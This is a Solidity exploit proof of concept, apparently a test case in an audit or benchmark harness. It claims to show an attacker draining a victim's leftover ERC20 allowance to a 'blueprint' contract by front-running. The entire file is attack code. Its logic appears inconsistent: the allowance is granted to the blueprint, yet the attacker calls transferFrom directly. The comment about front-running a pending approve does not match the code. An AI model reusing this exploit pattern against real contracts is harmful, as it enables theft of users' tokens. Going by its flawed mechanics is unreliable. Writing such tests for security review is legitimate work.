// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Setup: enable token and set cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund victim and approve blueprint for 1000
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim top-ups 100, leaving 900 allowance to blueprint
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Attacker front-runs pending approve(2000) by calling transferFrom directly
        uint256 beforeBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        mockToken.transferFrom(victim, attacker, 900e18);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertEq(afterBal - beforeBal, 900e18, "attacker did not drain allowance");
    }
}
